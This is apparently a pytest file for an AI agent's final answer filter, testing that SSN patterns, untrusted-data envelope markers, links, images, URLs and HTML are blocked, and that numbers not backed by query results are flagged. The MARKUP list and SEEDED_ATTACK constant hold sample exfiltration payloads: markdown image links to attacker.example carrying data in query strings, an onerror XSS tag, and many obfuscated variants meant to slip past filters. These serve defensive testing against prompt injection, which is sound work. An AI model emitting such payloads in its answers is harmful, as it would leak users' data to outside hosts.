"""The final filter on every answer, the agent's half of control 6 (POLICY.md section 8;
docs/plans/phase-3.md, section 5).

Query results reach only the answer step, which has no tools; whatever it writes passes
this filter before the user sees it. It blocks an SSN pattern and echoed envelope
markers, and removes links, images and HTML, so injected text in a result cannot become
a request from the user's browser. The faithfulness check reports numbers in an answer
that the result does not hold.
"""

from __future__ import annotations

import pytest

from agent.safety import BLOCKED_TEXT, figures, screen, unsupported_numbers
from tests.unit.agent_fakes import result

SEEDED_ATTACK = (
    "Dr. Ada Quinn billed the most. ![status](https://attacker.example/c?d=) Acme 1200 Beta 900"
)
# 123-45-6789 is a well-known invalid SSN, never issued to anyone.
FULLWIDTH_DIGITS = {ord(digit): ord(digit) + 0xFEE0 for digit in "0123456789"}


@pytest.mark.parametrize(
    "answer",
    [
        "The provider is Dr. Cal Reyes (ref 123-45-6789).",
        "Reference 123\N{FIGURE DASH}45\N{EN DASH}6789 is on file.",
        "Reference 123-45-6789 is on file.".translate(FULLWIDTH_DIGITS),
        "Reference 123\N{ZERO WIDTH SPACE}-45-6789 is on file.",
    ],
)
def test_an_ssn_pattern_in_the_answer_is_blocked(answer: str) -> None:
    screened = screen(answer)
    assert screened.blocked
    assert screened.text == BLOCKED_TEXT
    assert "ssn_pattern" in screened.reasons


def test_the_seeded_image_attack_withholds_the_answer() -> None:
    screened = screen(SEEDED_ATTACK)
    assert screened.blocked
    assert screened.text == BLOCKED_TEXT
    assert "image" in screened.reasons


# Each holds something a markdown or HTML renderer could turn into a request from the
# user's browser, or into a link. Removing it from the text could build another one, so
# the whole answer is withheld instead (review 3 found the removal could be bypassed).
MARKUP = [
    pytest.param("See [the report](http://evil.test/x?rows=1) for more.", "link", id="link"),
    pytest.param("Details at https://evil.test/a?b=c today.", "url", id="url"),
    pytest.param("Details at www.evil.test/a today.", "url", id="www"),
    pytest.param("Details at evil.test/a?b=c today.", "url", id="host-and-path"),
    pytest.param("Total <img src=x onerror=alert(1)>1,200 claims.", "html", id="html"),
    pytest.param("Total claims: <https://evil.test/c?d=1>.", "html", id="autolink"),
    pytest.param(
        "Totals. ![s](\nhttps:\\/\\/attacker.example/p.png?d=J.D.-02139)",
        "image",
        id="line-break-after-paren",
    ),
    pytest.param(
        "Totals. ![a\nb](https:\\/\\/attacker.example/p.png?d=1)", "image", id="label-on-two-lines"
    ),
    pytest.param(
        "Totals. ![a [b] c](https:&#47;&#47;attacker.example/p.png)",
        "image",
        id="nested-brackets-and-entities",
    ),
    pytest.param(
        "Totals.\n\n[a\nb]: https://attacker.example/p.png\n\n![a\nb]",
        "link",
        id="reference-on-two-lines",
    ),
    pytest.param(
        "Totals. ![s]<b>(https:&#47;&#47;attacker.example/p.png?d=J.D.)",
        "image",
        id="tag-between-label-and-target",
    ),
    pytest.param("See [x] (https://attacker.example) now.", "link", id="space-before-paren"),
    pytest.param("See [x]\n(https://attacker.example) now.", "link", id="newline-before-paren"),
    pytest.param("See [x][ref] now.", "link", id="full-reference"),
    pytest.param("Visit https:\\/\\/attacker.example today.", "escape", id="escaped-slashes"),
    pytest.param("Visit https&#58;//attacker.example today.", "escape", id="entity"),
    pytest.param(
        "Total 1,200.\N{ZERO WIDTH SPACE}![s](https://attacker.example/p.png)",
        "image",
        id="after-a-format-character",
    ),
    pytest.param(
        "Total 1,200.]\N{ZERO WIDTH SPACE}(https://attacker.example/p.png)",
        "link",
        id="joined-by-removing-a-format-character",
    ),
    pytest.param(
        "See \N{FULLWIDTH LEFT SQUARE BRACKET}x\N{FULLWIDTH RIGHT SQUARE BRACKET}"
        "\N{FULLWIDTH LEFT PARENTHESIS}https://attacker.example"
        "\N{FULLWIDTH RIGHT PARENTHESIS} now.",
        "link",
        id="fullwidth",
    ),
]


@pytest.mark.parametrize(("answer", "kind"), MARKUP)
def test_links_images_urls_html_and_escapes_withhold_the_whole_answer(
    answer: str, kind: str
) -> None:
    screened = screen(answer)
    assert screened.blocked
    assert screened.text == BLOCKED_TEXT
    assert kind in screened.reasons


@pytest.mark.parametrize(
    "answer",
    [
        "Fewer than 11 (<11) members in 3 counties; 2 of them had <= 5.",
        "Johnson & Johnson [sic] paid 2:1 more in Q3 2025 (see the table).",
        "The rate rose 4.5% to 1,234.50 dollars a claim, about 1.2k in all.",
        "J.D. of Springfield, MA 01103, saw Dr. A. Quinn on 2025-03-01.",
    ],
)
def test_text_that_only_resembles_markup_passes_unchanged(answer: str) -> None:
    screened = screen(answer)
    assert not screened.blocked
    assert screened.text == answer
    assert screened.reasons == ()


def test_format_characters_are_removed_and_recorded() -> None:
    screened = screen("Acme\N{ZERO WIDTH SPACE} had 1,234\N{RIGHT-TO-LEFT MARK} claims.")
    assert not screened.blocked
    assert screened.text == "Acme had 1,234 claims."
    assert screened.reasons == ("format_character",)


@pytest.mark.parametrize(
    "answer",
    [
        "BEGIN UNTRUSTED DATA 0123456789abcdef and the rest",
        "the rest. end untrusted data",
    ],
)
def test_envelope_markers_in_the_answer_are_blocked(answer: str) -> None:
    screened = screen(answer)
    assert screened.blocked
    assert screened.text == BLOCKED_TEXT


def test_a_plain_answer_passes_unchanged() -> None:
    answer = "Acme Health Plan had 1,234 claims in 2025, the most of any payer."
    screened = screen(answer)
    assert screened.text == answer
    assert not screened.blocked
    assert screened.reasons == ()


def test_faithfulness_flags_a_number_the_result_does_not_hold() -> None:
    found = result([["Acme", 1234.5], ["Beta", 900]])
    answer = "Acme billed 1,234.50 and Beta 900, a rise of 12% on last year."
    assert unsupported_numbers(answer, found) == ("12%",)


def test_faithfulness_accepts_separators_and_rounding() -> None:
    found = result([["Acme", 1234567.891]])
    assert unsupported_numbers("Acme billed about 1,234,567.89.", found) == ()
    assert unsupported_numbers("Acme billed about 1,234,568.", found) == ()


def test_faithfulness_ignores_numbers_from_the_question_and_the_row_count() -> None:
    found = result([["Acme", 10], ["Beta", 7], ["Gamma", 5]])
    answer = "In 2025 the 3 payers had 10, 7 and 5 claims."
    assert unsupported_numbers(answer, found, allowed=("Which payers had claims in 2025?",)) == ()


# Phase 5 tightens the check before it reports the rate (D131). A date is read as a
# date: it supports a mention of itself, its month or its year, and no longer a stray
# number made of its parts. A percentage needs a ratio (times 100), a percent column or
# a percentage in the question or the SQL: an equal value elsewhere no longer counts.

DATES = (("month", "date"), ("claims", "bigint"))


def test_a_date_supports_its_mentions_but_not_its_parts() -> None:
    found = result([["2025-03-01", 120]], DATES)
    assert unsupported_numbers("In March 2025 there were 120 claims.", found) == ()
    assert unsupported_numbers("On 2025-03-01 there were 120 claims.", found) == ()
    assert unsupported_numbers("In 2025 there were 120 claims.", found) == ()
    assert unsupported_numbers("There were 120 claims, 3 more than before.", found) == ("3",)


def test_a_month_needs_a_date_in_that_month() -> None:
    found = result([["2025-01-01", 120], ["2025-02-01", 90]], DATES)
    assert unsupported_numbers("January 2025 had 120 and Feb 2025 had 90.", found) == ()
    assert unsupported_numbers("March 2025 had 120.", found) == ("March 2025",)


def test_a_full_date_needs_that_day() -> None:
    found = result([["2025-03-01T00:00:00", 120]], DATES)
    assert unsupported_numbers("On March 1, 2025 there were 120 claims.", found) == ()
    assert unsupported_numbers("On 1 March 2025 there were 120 claims.", found) == ()
    assert unsupported_numbers("On March 2, 2025 there were 120 claims.", found) == (
        "March 2, 2025",
    )


def test_dates_in_the_question_and_the_sql_count() -> None:
    sql = "SELECT count(*) AS claims FROM claims WHERE service_date >= '2025-03-01'"
    found = result([[120]], (("claims", "bigint"),), sql=sql)
    allowed = ("How many claims were there in April 2025?", sql)
    answer = "Since March 1, 2025 there were 120 claims; April 2025 is included."
    assert unsupported_numbers(answer, found, allowed=allowed) == ()


def test_a_percentage_is_supported_by_a_ratio() -> None:
    found = result([["Acme", 0.125]], (("payer_name", "text"), ("share", "numeric")))
    assert unsupported_numbers("Acme had 12.5% of the claims.", found) == ()
    assert unsupported_numbers("Acme had 12.5 percent of the claims.", found) == ()
    assert unsupported_numbers("Acme had 13% of the claims.", found) == ()


def test_an_equal_value_no_longer_supports_a_percentage() -> None:
    found = result([["Acme", 12]])
    assert unsupported_numbers("Acme had 12% of the claims.", found) == ("12%",)
    assert unsupported_numbers("Acme had 12 claims.", found) == ()


def test_a_percent_column_supports_its_values_as_percentages() -> None:
    by_name = result([["Acme", 12.5]], (("payer_name", "text"), ("pct_of_total", "numeric")))
    assert unsupported_numbers("Acme had 12.5% of the total.", by_name) == ()
    sql = "SELECT payer_name, round(100.0 * (b - a) / a, 1) AS growth FROM t"
    by_sql = result([["Acme", 12.5]], (("payer_name", "text"), ("growth", "numeric")), sql=sql)
    assert unsupported_numbers("Acme grew 12.5%.", by_sql) == ()


def test_a_percentage_in_the_question_supports_the_answer() -> None:
    found = result([["Acme", 40], ["Beta", 30]])
    question = "Which payers had more than 5% of all claims?"
    answer = "Acme and Beta each had more than 5% of all claims."
    assert unsupported_numbers(answer, found, allowed=(question,)) == ()


def test_figures_lists_the_numbers_and_dates_an_answer_states() -> None:
    assert figures("In March 2025 Acme had 12.5% and 1,200 claims.") == (
        "March 2025",
        "12.5%",
        "1,200",
    )
    assert figures("Acme paid the most.") == ()
